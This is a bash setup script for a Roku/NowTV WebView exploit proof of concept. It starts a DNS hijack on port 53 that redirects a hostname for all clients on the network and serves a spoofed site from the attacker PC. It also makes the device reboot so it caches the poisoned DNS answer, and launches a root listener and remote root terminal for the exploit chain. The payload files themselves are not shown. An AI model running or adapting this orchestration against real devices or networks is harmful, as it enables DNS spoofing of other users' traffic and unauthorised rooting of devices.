#!/usr/bin/env bash
# One-shot setup for the Roku/NowTV WebView PoC workspace, driven by
# webview/config.json.
#
#   sudo ./setup.sh <nowtv-ip>   start everything and stay in the foreground
#                               (Ctrl-C stops DNS, webview and root listener)
#   sudo ./setup.sh dns         start ONLY the DNS hijack in the background
#                               (no device needed; dns-stop stops it)
#   sudo ./setup.sh dns-stop
#   sudo ./setup.sh stop
#   sudo ./setup.sh restart <nowtv-ip>
#   sudo ./setup.sh status
#
# Needs root because the DNS hijack listens on UDP :53. If not root it
# re-runs itself through sudo.
#
# webview/config.json:
#   network.hostname        name the device resolves to this PC
#   network.port            public HTTP port site.py listens on (80)
#   network.backendPort     internal webview server port (3002)
#   setup.installAppstore   also deploy the appstore repo (needs the device)
#   listeners.externalTerm  root terminal after root (tools/root_patch.py)
#   verboseLogs             extra output here and in the console
#
# No TLS/certs: DNS points the name at this PC and the Bun server answers.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"

usage() {
  cat <<EOF
usage: sudo $0 [-h] [-v] [start|stop|restart|status|dns|dns-stop] [nowtv-ip]

  nowtv-ip         required to start (used for ECP calls and the appstore deploy)
  dns              start only the DNS hijack, in the background (no device)
  dns-stop         stop only the DNS hijack
  -h, --help       show this help
  -v, --verbose    verbose output: config, commands and a live DNS log tail

examples:
  sudo $0 <device-ip>
  sudo $0 -v <device-ip>
  sudo $0 dns
  sudo $0 status
EOF
}

for arg in "$@"; do
  case "$arg" in
    -h|--help) usage; exit 0 ;;
  esac
done

WV="$ROOT/webview"
RUN=/tmp/roku-poc
mkdir -p "$RUN"

cfg() {
  python3 "$WV/tools/jsonc.py" "${POC_CONFIG:-$ROOT/config.jsonc}" "$@"
}

detect_pc_ip() {
  local ip
  ip=$(ip -4 route get 1.1.1.1 2>/dev/null | awk '{for (i=1;i<=NF;i++) if ($i=="src") { print $(i+1); exit }}')
  [ -n "$ip" ] || ip=$(ip -4 -o addr show scope global 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -1)
  printf '%s' "$ip"
}

app_running() { # app_running <id>: ECP reports this app as active
  curl -s -m 3 "http://$DEVICE_IP:8060/query/active-app" 2>/dev/null |
    grep -q "id=\"$1\""
}

launch_app() { # launch_app <id>: launch and confirm it stays open, retrying
  local id=$1 attempt i code
  for attempt in 1 2 3; do
    code=$(curl -s -m 5 -o /dev/null -w '%{http_code}' -X POST \
      "http://$DEVICE_IP:8060/launch/$id" 2>/dev/null || true)
    for i in $(seq 1 10); do
      sleep 2
      if app_running "$id"; then
        say "App $id is running"
        return 0
      fi
    done
    say "App $id did not stay open (attempt $attempt, http ${code:-error}) - retrying"
  done
  return 1
}

ecp_info() { # read-only ECP state of the NowTV device
  local info mode dev
  info=$(curl -s -m 3 "http://$DEVICE_IP:8060/query/device-info" 2>/dev/null || true)
  [ -n "$info" ] || { printf 'unreachable'; return; }
  mode=$(printf '%s' "$info" | sed -n 's:.*<ecp-setting-mode>\([^<]*\)</ecp-setting-mode>.*:\1:p')
  dev=$(printf '%s' "$info" | sed -n 's:.*<keyed-developer-id>\([^<]*\)</keyed-developer-id>.*:\1:p')
  printf 'mode=%s developer=%s' "${mode:-?}" "${dev:-none}"
}

PC_IP=$(detect_pc_ip)
HOSTNAME_=$(cfg network hostname)
PORT=$(cfg network port)
PORT=${PORT:-80}
BACKEND_PORT=$(cfg network backendPort)
BACKEND_PORT=${BACKEND_PORT:-3002}
DEVICE_IP=""
INSTALL_APPSTORE=$(cfg setup installAppstore)
EXT_TERM=$(cfg listeners externalTerm enabled)
EXT_PORT=$(cfg listeners externalTerm port)
DROP_PORT=$(cfg listeners drop port)
DROP_PORT=${DROP_PORT:-4466}
ROOT_PORT=$(cfg listeners root port)
ROOT_PORT=${ROOT_PORT:-5566}
ECP_MODE=$(cfg device ecpMode)
DEVMODE=$(cfg device developerMode)
LAUNCH_APP=$(cfg device launchApp)
VERBOSE=$([ "$(cfg verboseLogs)" = "True" ] && echo 1 || echo 0)

# ./setup.sh [-h] [-v] [start|stop|restart|status] [nowtv-ip]
CMD=start
for arg in "$@"; do
  case "$arg" in
    -h|--help) usage; exit 0 ;;
    -v|--verbose) VERBOSE=1 ;;
    start|stop|restart|status|dns|dns-stop) CMD=$arg ;;
    -*) echo "unknown option: $arg (try -h)"; exit 1 ;;
    *) DEVICE_IP=$arg ;;
  esac
done

# :53 needs root.  status is read-only, so it runs unprivileged.
if [ "$CMD" != status ] && [ "$(id -u)" != 0 ]; then
  echo "== re-running with sudo (DNS on :53 needs root)"
  exec sudo -E -- "$0" "$@"
fi

say() { echo "== $*"; }
proc_cmd() { tr '\0' ' ' < "/proc/$1/cmdline" 2>/dev/null; }
proc_alive() { [ -n "$1" ] && [ -d "/proc/$1" ]; }
running() { # running <pidfile> [cmdline-pattern]: pid is alive and is that process
  [ -f "$1" ] || return 1
  local pid; pid=$(cat "$1" 2>/dev/null) || return 1
  proc_alive "$pid" || return 1
  [ -z "${2:-}" ] || case "$(proc_cmd "$pid")" in *"$2"*) return 0 ;; *) return 1 ;; esac
  return 0
}

launch() { # launch <name> <log> <cmd...>
  local name=$1 log=$2
  shift 2
  nohup env PYTHONUNBUFFERED=1 "$@" >>"$log" 2>&1 &
  local pid=$!
  echo "$pid" >"$RUN/$name.pid"
  sleep 1
  if kill -0 "$pid" 2>/dev/null; then
    echo "   $name pid $pid (log $log)"
  else
    echo "   $name FAILED - last output:"
    tail -5 "$log" 2>/dev/null | sed 's/^/   | /'
    return 1
  fi
}

pids_on_port() { # pids_on_port <port> <tcp|udp>
  local port=$1 proto=$2 flag
  [ "$proto" = tcp ] && flag=t || flag=u
  ss -ln"$flag"p 2>/dev/null | grep -E ":$port( |$)" |
    grep -o 'pid=[0-9]*' | cut -d= -f2 | sort -u
}

port_busy() { # port_busy <port> <tcp|udp> on our address / all addresses
  local port=$1 proto=$2 flag
  [ "$proto" = tcp ] && flag=t || flag=u
  ss -ln"$flag" 2>/dev/null |
    grep -E "(\*|0\.0\.0\.0|\[::\]|$PC_IP):$port( |$)" >/dev/null
}

free_port() { # free_port <port> <tcp|udp> - the setup needs these ports
  local port=$1 proto=$2 pid cmd
  for pid in $(pids_on_port "$port" "$proto"); do
    cmd=$(tr '\0' ' ' < "/proc/$pid/cmdline" 2>/dev/null || true)
    case "$cmd" in
      *dnslog.py*|*site.py*|*server.js*|*root_patch.py*)
        echo "   freeing :$port (pid $pid: $cmd)"
        kill "$pid" 2>/dev/null || true
        ;;
    esac
  done
  sleep 0.5
}

is_ancestor() { # is_ancestor <pid>: true if pid is this process or one of its parents
  local p=$$ pp
  [ "$1" = "$p" ] && return 0
  while [ "$p" != 0 ] && [ "$p" != 1 ]; do
    pp=$(awk '{print $4}' "/proc/$p/stat" 2>/dev/null)
    [ -z "$pp" ] && return 1
    [ "$pp" = "$1" ] && return 0
    p=$pp
  done
  return 1
}

kill_matching() { # kill_matching <pkill -f pattern>, never our own process tree
  local pid
  for pid in $(pgrep -f "$1" 2>/dev/null); do
    is_ancestor "$pid" && continue
    kill "$pid" 2>/dev/null || true
  done
}

stop() {
  local f pid
  # KEEP_DNS=1: start() is about to reuse an already-running hijack.
  for f in webview site root dns; do
    [ "${KEEP_DNS:-0}" = 1 ] && [ "$f" = dns ] && continue
    if [ -f "$RUN/$f.pid" ]; then
      pid=$(cat "$RUN/$f.pid" 2>/dev/null || true)
      [ -n "$pid" ] && kill "$pid" 2>/dev/null || true
      rm -f "$RUN/$f.pid"
    fi
  done
  # orphans from earlier runs/hijack setups (old names included)
  [ "${KEEP_DNS:-0}" = 1 ] || kill_matching "dnslog\.py"
  kill_matching "site\.py"
  kill_matching "bun .*server\.js"
  kill_matching "webview/server\.py"
  kill_matching "root_patch\.py"
  # give them a moment to release :53/:80/:443/:$DROP_PORT/:$ROOT_PORT
  for f in 1 2 3 4 5; do
    if [ "${KEEP_DNS:-0}" = 1 ]; then
      port_busy "$PORT" tcp || port_busy 443 tcp ||
        port_busy "$DROP_PORT" tcp || port_busy "$ROOT_PORT" tcp || break
    else
      port_busy 53 udp || port_busy "$PORT" tcp || port_busy 443 tcp ||
        port_busy "$DROP_PORT" tcp || port_busy "$ROOT_PORT" tcp || break
    fi
    sleep 0.5
  done
  say stopped
}

device_uptime() {
  curl -s -m 2 "http://$DEVICE_IP:8060/query/device-info" 2>/dev/null |
    sed -n 's:.*<uptime>\([0-9]*\)</uptime>.*:\1:p'
}

wait_reboot() {
  # DNS answers are cached by the device at boot, so the hijack has to be up
  # before the device starts: ask for a reboot and wait for ECP to come back.
  local before now i
  before=$(device_uptime)
  if [ -t 0 ]; then
    say "reboot the NowTV now (Settings > System > Power > System restart)"
    printf '   press Enter once it is rebooting... '
    read -r _ || true
  else
    say "waiting for the NowTV to reboot (non-interactive)"
  fi
  say "waiting for ECP on $DEVICE_IP:8060"
  local seen_down=0
  for i in $(seq 1 120); do
    now=$(device_uptime)
    if [ -z "$now" ]; then
      seen_down=1
    elif [ "$seen_down" = 1 ] && { [ -z "$before" ] || [ "$now" -lt "$before" ]; }; then
      say "device is up (uptime ${now}s)"
      return 0
    elif [ "$seen_down" = 0 ] && [ "$i" -ge 10 ]; then
      # No reboot after ~20s: the hijack is already running, keep going.
      say "no reboot seen - continuing with the device already up (uptime ${now}s)"
      return 0
    fi
    sleep 2
  done
  say "device did not come back (ECP timeout)"
  return 1
}

start() {
  [ -n "$PC_IP" ] || { echo "could not detect the PC IP"; exit 1; }
  [ -n "$HOSTNAME_" ] || { echo "network.hostname missing in webview/config.json"; exit 1; }
  [ -n "$DEVICE_IP" ] ||
    { echo "NowTV IP required: sudo $0 <nowtv-ip>"; exit 1; }

  # Keep an already-running DNS hijack: restarting it is what causes the
  # device's cached answer to go stale.  Only the other components restart.
  local keep_dns=0
  if running "$RUN/dns.pid" dnslog.py; then
    keep_dns=1
    KEEP_DNS=1
    say "DNS hijack already up (pid $(cat "$RUN/dns.pid")) - keeping it"
  fi
  stop >/dev/null 2>&1 || true
  KEEP_DNS=0

  # :53, :80 and :443 are required by this setup: take them over.
  [ "$keep_dns" = 1 ] || free_port 53 udp
  free_port "$PORT" tcp
  free_port 443 tcp
  if [ "$keep_dns" != 1 ] && port_busy 53 udp; then
    say "WARNING: :53 is still held by a process outside this setup"
  fi
  if port_busy "$PORT" tcp; then
    say "WARNING: :$PORT is still held by a process outside this setup"
  fi

  if [ "$keep_dns" = 1 ]; then
    say "DNS hijack: $HOSTNAME_ -> $PC_IP (reusing pid $(cat "$RUN/dns.pid"))"
  else
    local pat
    pat="^$(printf '%s' "$HOSTNAME_" | sed 's/\./\\./g')\$"
    say "DNS hijack: $HOSTNAME_ -> $PC_IP for all clients (dnslog on $PC_IP:53)"
    if [ "$VERBOSE" = 1 ]; then
      say "  config: ${POC_CONFIG:-$ROOT/config.jsonc}"
      say "  pc=$PC_IP ecp-device=$DEVICE_IP hostname=$HOSTNAME_ port=$PORT"
      say "  dns cmd: python3 $WV/hijack/dnslog.py --listen $PC_IP --intercept $pat"
    fi
    launch dns "$RUN/dns.log" python3 "$WV/hijack/dnslog.py" --listen "$PC_IP" \
      --intercept "$pat"
  fi

  say "WebView server (backend): 127.0.0.1:$BACKEND_PORT (python3 webview/server.py)"
  launch webview "$RUN/webview.log" env PORT="$BACKEND_PORT" POC_HISTORY="$RUN/history.log" python3 "$WV/server.py"

  say "TLS front: $HOSTNAME_ -> $PC_IP :$PORT/:443 (python3 hijack/site.py)"
  launch site "$RUN/site.log" env \
    POC_BACKEND="127.0.0.1:$BACKEND_PORT" \
    POC_HTTP_LISTEN="0.0.0.0:$PORT" \
    POC_TARGET_HOST="$HOSTNAME_" \
    python3 "$WV/hijack/site.py"

  wait_reboot || true

  say "ECP ($DEVICE_IP:8060): $(ecp_info)"
  if [ -n "$LAUNCH_APP" ]; then
    launch_app "$LAUNCH_APP" ||
      say "Could not keep app $LAUNCH_APP open - open it manually"
  fi
  if [ "$VERBOSE" = 1 ]; then
    say "  device config: ecpMode=${ECP_MODE:--} developerMode=${DEVMODE:--} launchApp=${LAUNCH_APP:--} (applied after root)"
  fi

  if [ "$EXT_TERM" = "True" ]; then
    say "External terminal: will start on :$EXT_PORT after root (root_patch.py)"
  else
    say "External terminal: disabled (listeners.externalTerm.enabled=false)"
  fi

  if [ "$INSTALL_APPSTORE" = "True" ]; then
    say "Installing appstore on $DEVICE_IP: appstore/deploy.sh"
    ( cd "$ROOT/appstore" && DEVICE_IP="$DEVICE_IP" KEEP_ROOT_LISTENER=1 ./deploy.sh ) ||
      say "appstore deploy failed (device/harness not ready?)"
  else
    say "Appstore install: disabled (setup.installAppstore=false)"
  fi

  # Required for the exploit.  The appstore deploy already started one when it
  # ran the chain (KEEP_ROOT_LISTENER=1), so reuse it instead of rooting twice.
  # Only reuse a listener that actually holds both ports: a stale root_patch.py
  # would make the new one die with EADDRINUSE.
  local pids pid reuse=""
  pids=$( { pids_on_port "$DROP_PORT" tcp; pids_on_port "$ROOT_PORT" tcp; } | sort -u)
  if [ "$(printf '%s\n' "$pids" | grep -c .)" = 1 ]; then
    pid=$pids
    case "$(proc_cmd "$pid")" in
      *root_patch.py*) reuse=$pid ;;
    esac
  fi
  if [ -n "$reuse" ]; then
    say "Root listener already on :$DROP_PORT/:$ROOT_PORT (pid $reuse) - reusing it"
  else
    [ -n "$pids" ] && free_port "$DROP_PORT" tcp && free_port "$ROOT_PORT" tcp
    say "Root listener: webview/tools/root_patch.py (drop :$DROP_PORT, root :$ROOT_PORT)"
    launch root "$RUN/root.log" env POC_HISTORY="$RUN/history.log" DEVICE_IP="$DEVICE_IP" python3 "$WV/tools/root_patch.py"
  fi

  echo
  say "point the device DNS at $PC_IP, then open the target app"
}

status() {
  local f label pat
  for f in dns webview site root; do
    case $f in
      dns) label="dnslog :53"; pat=dnslog.py ;;
      webview) label="webview :$BACKEND_PORT"; pat=server.py ;;
      site) label="site.py :$PORT/:443"; pat=site.py ;;
      root) label="root listener :$DROP_PORT/$ROOT_PORT"; pat=root_patch.py ;;
    esac
    if running "$RUN/$f.pid" "$pat"; then
      echo "up    $label (pid $(cat "$RUN/$f.pid"))"
    else
      echo "DOWN  $label"
    fi
  done
}

dns_only() {
  # Keep the hijack up on its own (e.g. while the device is rebooted or while
  # another setup step runs), so the device's DNS cache is always pointed here.
  [ -n "$PC_IP" ] || { echo "could not detect the PC IP"; exit 1; }
  [ -n "$HOSTNAME_" ] || { echo "network.hostname missing in config"; exit 1; }
  local pat
  pat="^$(printf '%s' "$HOSTNAME_" | sed 's/\./\\./g')\$"
  if running "$RUN/dns.pid" dnslog.py; then
    say "DNS hijack already running (pid $(cat "$RUN/dns.pid")): $HOSTNAME_ -> $PC_IP"
    return 0
  fi
  free_port 53 udp
  port_busy 53 udp &&
    say "WARNING: :53 is still held by a process outside this setup"
  say "DNS hijack: $HOSTNAME_ -> $PC_IP (dnslog on $PC_IP:53)"
  launch dns "$RUN/dns.log" python3 "$WV/hijack/dnslog.py" --listen "$PC_IP" \
    --intercept "$pat"
  say "DNS runs in the background; stop it with: sudo $0 dns-stop"
}

dns_stop() {
  local pid
  if [ -f "$RUN/dns.pid" ]; then
    pid=$(cat "$RUN/dns.pid" 2>/dev/null || true)
    [ -n "$pid" ] && kill "$pid" 2>/dev/null || true
    rm -f "$RUN/dns.pid"
  fi
  kill_matching "dnslog\.py"
  say "dns stopped"
}

hold() {
  # Stay in the foreground so Ctrl-C (or kill) stops everything.
  say "running - Ctrl-C to stop"
  if [ "$VERBOSE" = 1 ]; then
    tail -n 20 -f "$RUN/dns.log" &
    TAILPID=$!
    trap 'kill $TAILPID 2>/dev/null; stop; exit 0' INT TERM
    wait $TAILPID || true
  else
    # 1s chunks: a TERM to the shell alone is handled within a second.
    trap 'stop; exit 0' INT TERM
    while :; do sleep 1; done
  fi
}

case "$CMD" in
  start) start; hold ;;
  stop) stop ;;
  restart) stop; sleep 1; start; hold ;;
  status) status ;;
  dns) dns_only ;;
  dns-stop) dns_stop ;;
  *) echo "usage: $0 [start|stop|restart|status|dns|dns-stop] [nowtv-ip]"; exit 1 ;;
esac
